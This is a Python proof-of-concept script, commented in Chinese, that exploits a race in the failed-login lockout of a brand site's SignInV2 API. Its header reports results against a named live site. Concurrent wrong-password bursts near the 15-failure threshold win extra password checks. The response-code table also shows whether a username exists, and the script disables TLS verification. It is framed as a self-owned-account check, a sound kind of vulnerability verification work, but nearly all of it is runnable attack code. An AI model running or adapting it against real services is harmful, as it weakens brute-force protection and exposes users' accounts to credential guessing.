#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MemberSite 品牌站 POST /api/Site/SignInV2 —— 失败锁定「阈值判定非原子」并发竞态验证

结论形状：
  串行时 loginErrorCount 严格 +1，第 15 次失败当发即锁；
  但在计数逼近 15 的临界点，同批并发投 N 发错误口令，
  计数会被推到 15 .. 15+(N-1)，且这些 >15 的请求仍以 errorCode 1104 作答
  （= 口令被真实校验过），即单批最多额外获得 N-1 次口令尝试机会。

实测回显（www.12bangkok.com，2026-11-13）：
  轮1 count=6 起 8 并发 → 8/8 1104，count = 7,8,9,10,11,12,13,14（互异无缺）
  轮2 count=14 起 8 并发 → 6 发 200/309B/1104，count = 15,16,17,18,19,20
                           2 发 200/226B/1102
  收尾 正确口令登录 → 200/226B/1102（锁定真生效）

两轮并发缺一不可：
  轮1（远离阈值）：验证「计数自增是原子的」——增量 == 请求数，无重复无缺失。
                  这一轮的作用是排除「计数丢失更新」这个替代解释，否则轮2 的
                  越界会被误判成并发写丢了计数。
  轮2（阈值临界）：决定性。统计有多少发返回 1104 且 loginErrorCount > 15。

用法：
  # 前置：自控账号，且明确授权对它做失败计数写入（会真实锁号）
  python3 signinv2_lockout_race.py --host https://<brand-host> --site-id 101 \
      --user <self-owned-account> --conc 8 --pre-push 14

  # 锁定是否真正生效（可选，需要该账号的真实口令）
  python3 signinv2_lockout_race.py ... --known-password '<real-pass>'

依赖：python3 标准库（http.client + threading），无需 requests。
"""

import argparse
import base64
import http.client
import json
import random
import ssl
import string
import sys
import threading
import time
import urllib.parse

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

# 三档判据（SignInV2）
TIER = {
    1101: "NOT_EXIST",        # 200/226B 用户名不存在（永不产生计数）
    1104: "EXISTS_UNLOCKED",  # 200/354B 存在未锁，data.loginErrorCount = 服务端持久计数
    1102: "EXISTS_LOCKED",    # 200/226B 已锁
}
# errorCode 1104 但 message 含 "Account locked due to 15 failed attempts."
#   表示「本次仍校验了口令，且这一发把账号推入锁定」——这正是越界的证据。


def rand(n=10):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def b64(s):
    return base64.b64encode(s.encode()).decode()


class Client:
    """每线程一条 keep-alive 连接；预热后复用，避免首轮 TLS 握手噪声。"""

    def __init__(self, host, site_id):
        u = urllib.parse.urlsplit(host)
        self.host = host.rstrip("/")
        self.netloc = u.netloc
        self.origin = "%s://%s" % (u.scheme, u.netloc)
        self.site_id = str(site_id)
        self.timeout = 25
        self.conn = None
        self.scheme = u.scheme
        self.hostname = u.hostname
        self.port = u.port or (443 if u.scheme == "https" else 80)

    def connect(self):
        if self.scheme == "https":
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            self.conn = http.client.HTTPSConnection(self.hostname, self.port,
                                                    timeout=self.timeout, context=ctx)
        else:
            self.conn = http.client.HTTPConnection(self.hostname, self.port, timeout=self.timeout)

    def post(self, path, body):
        if self.conn is None:
            self.connect()
        payload = json.dumps(body).encode()
        hdrs = {
            "Host": self.netloc,
            "Content-Type": "application/json",
            "x-site-id": self.site_id,
            "Origin": self.origin,
            "User-Agent": UA,
            "Content-Length": str(len(payload)),
        }
        t0 = time.time()
        try:
            self.conn.request("POST", path, body=payload, headers=hdrs)
            r = self.conn.getresponse()
            raw = r.read()
            status = r.status
        except Exception:
            # 连接坏了就重建一次（首轮预热的意义就在这）
            try:
                self.conn.close()
            except Exception:
                pass
            self.conn = None
            self.connect()
            self.conn.request("POST", path, body=payload, headers=hdrs)
            r = self.conn.getresponse()
            raw = r.read()
            status = r.status
        dt = int((time.time() - t0) * 1000)
        try:
            j = json.loads(raw or b"{}")
        except Exception:
            j = {}
        d = j.get("data") if isinstance(j.get("data"), dict) else {}
        return {
            "http": status,
            "len": len(raw),
            "ms": dt,
            "errorCode": j.get("errorCode"),
            "tier": TIER.get(j.get("errorCode"), "OTHER"),
            "count": d.get("loginErrorCount"),
            "msg": (j.get("message") or "").replace("\n", " / "),
        }

    def signin(self, user, password):
        # 每发唯一 cb，排除边缘缓存/回放
        return self.post("/api/Site/SignInV2?cb=" + rand(),
                         {"userName": user, "userpwd": b64(password)})

    def warm(self):
        # 控制组：同批必做。正常 = 200/errorCode 0。
        # 既证明信道通、后端活，又把 TLS 连接建好供后续复用。
        return self.post("/api/Site/GetIpCountry?cb=" + rand(), {})


def show(tag, r):
    print("  [%-10s] http=%s len=%sB %sms errorCode=%s tier=%-15s count=%s  %s"
          % (tag, r.get("http"), r.get("len"), r.get("ms"), r.get("errorCode"),
             r.get("tier"), r.get("count"), (r.get("msg") or "")[:90]))


def burst(host, site_id, user, password, n, warm=True):
    """N 线程各自独立连接，预热后 barrier 同时放行。"""
    results = [None] * n
    barrier = threading.Barrier(n, timeout=60)

    def worker(i):
        c = Client(host, site_id)
        try:
            if warm:
                c.warm()          # 先把 TLS 建好，避免把 SSLError 当成"服务端没响应"
            barrier.wait()        # 同时起跑
            results[i] = c.signin(user, password)
        except Exception as e:
            results[i] = {"error": repr(e), "tier": "CHANNEL_FAIL"}
        finally:
            try:
                c.conn.close()
            except Exception:
                pass

    ts = [threading.Thread(target=worker, args=(i,)) for i in range(n)]
    for t in ts:
        t.start()
    for t in ts:
        t.join(90)
    return results


def parallel_count(results):
    return sum(1 for r in results if isinstance(r, dict) and r.get("errorCode"))


def main():
    ap = argparse.ArgumentParser(description="SignInV2 lockout-threshold non-atomic race checker")
    ap.add_argument("--host", required=True, help="https://<brand-host>")
    ap.add_argument("--site-id", default="101")
    ap.add_argument("--user", required=True, help="自控账号（会写入真实失败计数）")
    ap.add_argument("--conc", type=int, default=8, help="单批并发数 N（理论上限增益 N-1）")
    ap.add_argument("--pre-push", type=int, default=14,
                    help="第二轮并发前把计数串行推到该值（阈值 15 的临界点 = 阈值-1）")
    ap.add_argument("--threshold", type=int, default=15, help="锁定阈值，默认 15")
    ap.add_argument("--delay", type=float, default=1.5, help="串行间隔秒")
    ap.add_argument("--known-password", default=None,
                    help="可选：并发结束后用正确口令登录，验证锁定仍生效")
    ap.add_argument("--skip-atomicity", action="store_true",
                    help="跳过轮1（不推荐：跳过就无法排除计数丢失更新）")
    args = ap.parse_args()

    bad_pwd = "not-a-password-" + rand(6)   # 恒为错误口令，绝不用来猜真实口令
    print("[*] target=%s site-id=%s user=%s conc=%d threshold=%d"
          % (args.host, args.site_id, args.user, args.conc, args.threshold))

    c0 = Client(args.host, args.site_id)
    ctl = c0.warm()
    print("[0] control GetIpCountry:", end="")
    show("control", ctl)
    if ctl.get("errorCode") != 0:
        print("[!] 控制组异常 → 先解决信道/地域/边缘拦截，别急着下结论")
        return 2

    # ---------- 阶段 A：串行确认计数绑定真实账号且严格 +1 ----------
    print("\n[A] 串行基线（期望 loginErrorCount 严格 +1）")
    seq = []
    for i in range(3):
        r = c0.signin(args.user, bad_pwd)
        show("serial#%d" % (i + 1), r)
        if r.get("count") is not None:
            seq.append(r["count"])
        time.sleep(args.delay)
    mono = len(seq) > 1 and all(b == a + 1 for a, b in zip(seq, seq[1:]))
    print("[A] counts=%s monotonic=%s → %s"
          % (seq, mono, "计数绑在账号记录上，可继续" if mono else "不单调 → 换账号/换站，本条判据不适用"))
    if not mono:
        return 2
    cur = seq[-1]

    # ---------- 阶段 B（轮1）：远离阈值，验证计数自增原子 ----------
    if not args.skip_atomicity:
        print("\n[B] 轮1 并发 %d 发（远离阈值）：检测计数是否有丢失更新" % args.conc)
        rs = burst(args.host, args.site_id, args.user, bad_pwd, args.conc)
        for i, r in enumerate(rs, 1):
            show("b#%d" % i, r)
        cnts = sorted([r["count"] for r in rs if isinstance(r, dict) and r.get("count") is not None])
        ok = parallel_count(rs)
        print("[B] 业务响应 %d/%d  counts=%s" % (ok, args.conc, cnts))
        if len(cnts) == args.conc and len(set(cnts)) == args.conc \
                and cnts[-1] - cnts[0] == args.conc - 1 and cnts[0] == cur + 1:
            print("[B] 增量 == 请求数、值域连续无重复 → 计数自增原子（排除「计数丢失更新」）")
            cur = cnts[-1]
        else:
            print("[B] 计数出现重复/缺失 → 这是计数丢失更新，不是阈值竞态，本条结论不成立")
            return 3

    # ---------- 阶段 C（轮2）：把计数推到阈值临界，再并发一批 ----------
    if cur < args.pre_push:
        print("\n[C0] 串行把计数推到 %d（当前 %d）" % (args.pre_push, cur))
        while cur < args.pre_push:
            r = c0.signin(args.user, bad_pwd)
            show("push", r)
            if r.get("tier") == "EXISTS_LOCKED":
                print("[C0] 提前被锁在当前 count=%s → 阈值比假设低，重新标定 --threshold/--pre-push" % cur)
                return 3
            cur = r.get("count", cur)
            time.sleep(args.delay)

    # 注意：若 pre_push + conc > threshold，这一批就是「跨阈值批次」
    print("\n[C] 轮2 决定性：count=%d 起并发 %d 发（阈值 %d）" % (cur, args.conc, args.threshold))
    rs = burst(args.host, args.site_id, args.user, bad_pwd, args.conc)
    for i, r in enumerate(rs, 1):
        show("c#%d" % i, r)

    over = [r for r in rs if isinstance(r, dict)
            and r.get("errorCode") == 1104
            and isinstance(r.get("count"), int) and r["count"] > args.threshold]
    locked = [r for r in rs if isinstance(r, dict) and r.get("errorCode") == 1102]
    chan = [r for r in rs if isinstance(r, dict) and r.get("tier") == "CHANNEL_FAIL"]

    print("\n[判定] 1104 且 count>%d 的条数 = %d（理论上限 N-1 = %d）；1102 = %d；信道失败 = %d"
          % (args.threshold, len(over), args.conc - 1, len(locked), len(chan)))
    print("       越界 counts = %s" % sorted([r["count"] for r in over]))

    if chan:
        print("[!] 有 %d 发信道失败（SSLError/EOF）。这些**没到服务端也没计数**，"
              "会让增量看起来对不上；先预热/换出口复跑，不要据此下结论" % len(chan))

    if len(over) >= 1:
        print("[+] 阈值判定非原子成立：账号已被推过 %d 次失败，这些请求仍执行了口令校验，"
              "单批额外获得 %d 次尝试" % (args.threshold, len(over)))
    else:
        print("[-] 无任何 count>%d 的 1104 → 阈值判定是原子的，本条结论不成立" % args.threshold)

    # ---------- 阶段 D：锁定在并发结束后是否仍生效 ----------
    if args.known_password:
        print("\n[D] 并发后用正确口令登录（期望 1102 = 锁定真实生效，增益只是一次性）")
        c1 = Client(args.host, args.site_id)
        r = c1.post("/api/Site/SignInV2?cb=" + rand(),
                    {"userName": args.user, "userpwd": b64(args.known_password)})
        show("post-lock", r)
        if r.get("errorCode") == 1102:
            print("[D] 正确口令亦被拒 → 锁定真生效；越界增益限于跨阈值那一批，不构成无限口令验证")
        elif r.get("errorCode") == 1104 or r.get("count") is not None:
            print("[D] 正确口令未被锁拒 → 锁定未真正生效，问题级别需上调")
        else:
            print("[D] 非预期分支，人工判读")

    return 0


if __name__ == "__main__":
    sys.exit(main())